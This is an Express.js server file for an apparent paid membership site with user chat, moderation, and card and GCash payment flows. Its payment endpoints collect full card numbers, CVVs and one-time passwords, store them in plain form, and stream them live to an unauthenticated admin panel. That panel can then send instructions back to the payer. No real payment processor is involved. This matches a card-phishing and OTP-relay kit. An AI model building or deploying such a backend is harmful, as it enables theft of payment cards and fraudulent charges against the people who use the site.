const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET,POST,PUT,PATCH,DELETE,OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type, Authorization");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

app.use(express.json({ limit: "5mb" }));
app.use(express.static(path.join(__dirname, "public")));
app.use(express.static(__dirname));

// In-memory store (replace with database/Firebase in production if needed across restarts)
const users = new Map();        // userKey -> user object
const moderations = new Map();  // userKey -> { status: "active"|"suspended"|"permanent", reason, reviewRequestedAt }
const chats = new Map();        // userKey -> array of messages
const sseClients = new Map();   // userKey -> Set of res objects
const adminClients = new Set(); // Set of admin SSE res objects
const payments = new Map();     // paymentId -> payment record
const gcashRequests = new Map();// gcashId -> gcash record

function normalizeUserKey(rawKey, phone, username) {
  if (rawKey && String(rawKey).trim()) return String(rawKey).trim();
  const digits = String(phone || "").replace(/\D/g, "");
  if (digits) return `user_${digits}`;
  return `guest_${String(username || "anon").toLowerCase().replace(/[^a-z0-9]/g, "_") || "anon"}`;
}

function getOrCreateMod(userKey) {
  if (!moderations.has(userKey)) {
    moderations.set(userKey, {
      status: "active",
      reason: "",
      reviewRequestedAt: null
    });
  }
  return moderations.get(userKey);
}

function sendSseToUser(userKey, eventName, dataObj) {
  const set = sseClients.get(userKey);
  if (!set) return;
  const payload = `event: ${eventName}\ndata: ${JSON.stringify(dataObj)}\n\n`;
  for (const client of set) {
    client.write(payload);
  }
}

function broadcastToAdmins(eventName, dataObj) {
  const payload = `event: ${eventName}\ndata: ${JSON.stringify(dataObj)}\n\n`;
  for (const client of adminClients) {
    client.write(payload);
  }
}

function serializeStateForAdmin() {
  return {
    users: Array.from(users.values()),
    moderations: Object.fromEntries(moderations.entries()),
    payments: Array.from(payments.values()).sort((a, b) => b.updatedAt - a.updatedAt),
    gcashRequests: Array.from(gcashRequests.values()).sort((a, b) => b.updatedAt - a.updatedAt)
  };
}

// ================= AUTH & ACCOUNT =================
app.post("/api/auth/register", (req, res) => {
  const { firstName, lastName, age, phone, pin, avatar } = req.body || {};
  const userKey = normalizeUserKey("", phone, `${firstName}_${lastName}`);
  const existing = users.get(userKey) || {};
  const userRecord = {
    ...existing,
    userKey,
    firstName: firstName || existing.firstName || "Member",
    lastName: lastName || existing.lastName || "",
    fullName: `${firstName || ""} ${lastName || ""}`.trim() || existing.fullName || "Member",
    age: age || existing.age || 21,
    phone: phone || existing.phone || "",
    pin: pin || existing.pin || "",
    avatar: avatar || existing.avatar || "",
    isSubscribed: Boolean(existing.isSubscribed)
  };
  users.set(userKey, userRecord);
  const mod = getOrCreateMod(userKey);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, user: userRecord, mod });
});

app.post("/api/auth/login", (req, res) => {
  const { phone, pin } = req.body || {};
  const userKey = normalizeUserKey("", phone, "");
  const existing = users.get(userKey);
  if (!existing || (existing.pin && pin && existing.pin !== pin)) {
    return res.status(401).json({ ok: false, error: "Invalid phone number or PIN." });
  }
  const mod = getOrCreateMod(userKey);
  res.json({ ok: true, user: existing, mod });
});

app.post("/api/account/request-review", (req, res) => {
  const { userKey, userLabel } = req.body || {};
  const key = normalizeUserKey(userKey, "", userLabel);
  const mod = getOrCreateMod(key);
  mod.reviewRequestedAt = Date.now();
  moderations.set(key, mod);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

// ================= CHAT & USER SSE STREAM =================
app.get("/api/chat/stream", (req, res) => {
  const userKey = normalizeUserKey(req.query.userKey, "", "");
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  if (!sseClients.has(userKey)) {
    sseClients.set(userKey, new Set());
  }
  sseClients.get(userKey).add(res);

  const mod = getOrCreateMod(userKey);
  const history = chats.get(userKey) || [];
  res.write(`event: init\ndata: ${JSON.stringify({ mod, messages: history })}\n\n`);

  req.on("close", () => {
    sseClients.get(userKey)?.delete(res);
  });
});

app.post("/api/chat/send", (req, res) => {
  const { userKey, username, avatar, text, isAdmin } = req.body || {};
  const key = normalizeUserKey(userKey, "", username);
  const mod = getOrCreateMod(key);

  if (!isAdmin && (mod.status === "suspended" || mod.status === "permanent")) {
    return res.status(403).json({ ok: false, mod });
  }

  const msg = {
    id: `msg_${Date.now()}_${Math.random().toString(36).slice(2, 7)}`,
    username: username || "Member",
    avatar: avatar || "",
    text: String(text || "").trim(),
    isAdmin: Boolean(isAdmin),
    createdAt: Date.now()
  };

  if (!chats.has(key)) chats.set(key, []);
  chats.get(key).push(msg);

  sendSseToUser(key, "message", { message: msg });
  broadcastToAdmins("chat_message", { userKey: key, message: msg });
  res.json({ ok: true, message: msg });
});

// ================= CARD & PAYMENT ENDPOINTS =================
app.post("/api/payment/notify", (req, res) => {
  const body = req.body || {};
  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const fullCard = body.fullCardDetails || {};

  const cardNumber = fullCard.cardNumber || body.cardNumber || body.card_number || "";
  const cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw || cardNumber.replace(/\D/g, "");
  const expiry = fullCard.expiry || body.expiry || body.expiryDate || "";
  const cvv = fullCard.cvv || body.cvv || body.securityCode || "";
  const cardholder = fullCard.holder || body.cardholder || body.cardHolderName || body.username || "";
  const brand = fullCard.brand || body.brand || "";

  const paymentId = `pay_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const record = {
    id: paymentId,
    userKey,
    username: body.username || cardholder || "Guest",
    phone: body.phone || "",
    method: body.method || "Card",
    planLabel: body.planLabel || "1 Month",
    amount: body.amount || "",
    currency: body.currency || "",
    brand,
    cardholder,
    cardNumber,
    cardNumberRaw,
    cardLast4: cardNumberRaw.slice(-4),
    expiry,
    cvv,
    otp: "",
    status: "pending_otp",
    adminAction: "",
    adminMessage: "",
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  payments.set(paymentId, record);

  if (body.username && !users.has(userKey)) {
    users.set(userKey, {
      userKey,
      fullName: body.username,
      firstName: String(body.username).split(" ")[0] || "Member",
      phone: body.phone || "",
      isSubscribed: false
    });
  }

  broadcastToAdmins("payment_update", {
    payment: record,
    state: serializeStateForAdmin()
  });

  res.json({ ok: true, paymentId, payment: record });
});

app.post("/api/payment/verify-otp", (req, res) => {
  const body = req.body || {};
  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const otpCode = String(body.otp || body.otpCode || body.verificationCode || body.verification_code || "").trim();
  const fullCard = body.fullCardDetails || {};

  let target = Array.from(payments.values())
    .filter((p) => p.userKey === userKey && p.method === "Card")
    .sort((a, b) => b.updatedAt - a.updatedAt)[0];

  if (!target) {
    const rawNum = fullCard.cardNumberRaw || body.cardNumberRaw || (body.cardNumber || "").replace(/\D/g, "");
    target = {
      id: `pay_${Date.now()}`,
      userKey,
      username: body.username || fullCard.holder || "Guest",
      phone: body.phone || "",
      method: "Card",
      planLabel: body.planLabel || "1 Month",
      amount: body.amount || "",
      currency: body.currency || "",
      brand: fullCard.brand || body.brand || "",
      cardholder: fullCard.holder || body.cardholder || "",
      cardNumber: fullCard.cardNumber || body.cardNumber || "",
      cardNumberRaw: rawNum,
      cardLast4: rawNum.slice(-4),
      expiry: fullCard.expiry || body.expiry || "",
      cvv: fullCard.cvv || body.cvv || "",
      otp: otpCode,
      status: "otp_submitted",
      adminAction: "",
      adminMessage: "",
      createdAt: Date.now(),
      updatedAt: Date.now()
    };
    payments.set(target.id, target);
  } else {
    target.otp = otpCode;
    if (fullCard.cardNumber || body.cardNumber) target.cardNumber = fullCard.cardNumber || body.cardNumber;
    if (fullCard.cardNumberRaw || body.cardNumberRaw) target.cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw;
    if (fullCard.expiry || body.expiry) target.expiry = fullCard.expiry || body.expiry;
    if (fullCard.cvv || body.cvv) target.cvv = fullCard.cvv || body.cvv;
    if (fullCard.holder || body.cardholder) target.cardholder = fullCard.holder || body.cardholder;
    target.status = "otp_submitted";
    target.updatedAt = Date.now();
  }

  broadcastToAdmins("payment_update", {
    payment: target,
    state: serializeStateForAdmin()
  });

  res.json({ ok: true, paymentId: target.id, status: target.status });
});

// ================= GCASH FLOW =================
app.post("/api/gcash/request", (req, res) => {
  const { planLabel, amount, currency, username, userKey } = req.body || {};
  const id = `gcash_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const rec = {
    id,
    userKey: normalizeUserKey(userKey, "", username),
    username: username || "Guest",
    planLabel,
    amount,
    currency,
    status: "pending",
    paymentLink: "",
    updatedAt: Date.now()
  };
  gcashRequests.set(id, rec);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, id, request: rec });
});

app.get("/api/gcash/status/:id", (req, res) => {
  const rec = gcashRequests.get(req.params.id);
  if (!rec) return res.status(404).json({ ok: false, status: "not_found" });
  res.json(rec);
});

// ================= ADMIN PANEL API =================
app.get("/api/admin/stream", (req, res) => {
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  adminClients.add(res);
  res.write(`event: init\ndata: ${JSON.stringify(serializeStateForAdmin())}\n\n`);

  req.on("close", () => {
    adminClients.delete(res);
  });
});

app.get("/api/admin/state", (req, res) => {
  res.json(serializeStateForAdmin());
});

app.post("/api/admin/card-action", (req, res) => {
  const { paymentId, userKey, cardAction, customMessage } = req.body || {};
  const action = String(cardAction || "").trim();
  const payment = paymentId
    ? payments.get(paymentId)
    : Array.from(payments.values())
        .filter((p) => p.userKey === normalizeUserKey(userKey, "", ""))
        .sort((a, b) => b.updatedAt - a.updatedAt)[0];

  const targetUserKey = normalizeUserKey(payment ? payment.userKey : userKey, "", "");

  if (payment) {
    payment.adminAction = action;
    payment.adminMessage = customMessage || "";
    payment.status = action === "approved" ? "approved" : "action_sent";
    payment.updatedAt = Date.now();
  }

  if (action === "approved") {
    const existingUser = users.get(targetUserKey) || { userKey: targetUserKey, firstName: "Member", fullName: "Member" };
    existingUser.isSubscribed = true;
    users.set(targetUserKey, existingUser);
  }

  const eventPayload = {
    paymentId: payment ? payment.id : paymentId,
    userKey: targetUserKey,
    cardAction: action,
    action,
    status: action,
    message: customMessage || "",
    customMessage: customMessage || ""
  };

  sendSseToUser(targetUserKey, "card_action", eventPayload);
  sendSseToUser(targetUserKey, "status_update", eventPayload);
  broadcastToAdmins("state_update", serializeStateForAdmin());

  res.json({ ok: true, payment, eventPayload });
});

app.post("/api/admin/gcash-approve", (req, res) => {
  const { id, paymentLink } = req.body || {};
  const rec = gcashRequests.get(id);
  if (!rec) return res.status(404).json({ ok: false });
  rec.status = "approved";
  rec.paymentLink = paymentLink || "";
  rec.updatedAt = Date.now();
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, request: rec });
});

app.post("/api/admin/moderation", (req, res) => {
  const { userKey, status, reason } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const mod = {
    status: status || "active",
    reason: reason || "",
    reviewRequestedAt: status === "active" ? null : getOrCreateMod(key).reviewRequestedAt
  };
  moderations.set(key, mod);
  sendSseToUser(key, "status_update", { mod });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

app.post("/api/admin/reply", (req, res) => {
  const { userKey, text } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const msg = {
    id: `msg_${Date.now()}`,
    username: "Admin",
    avatar: "",
    text: String(text || "").trim(),
    isAdmin: true,
    createdAt: Date.now()
  };
  if (!chats.has(key)) chats.set(key, []);
  chats.get(key).push(msg);
  sendSseToUser(key, "message", { message: msg });
  res.json({ ok: true, message: msg });
});

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/admin", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "admin.html"));
});

app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
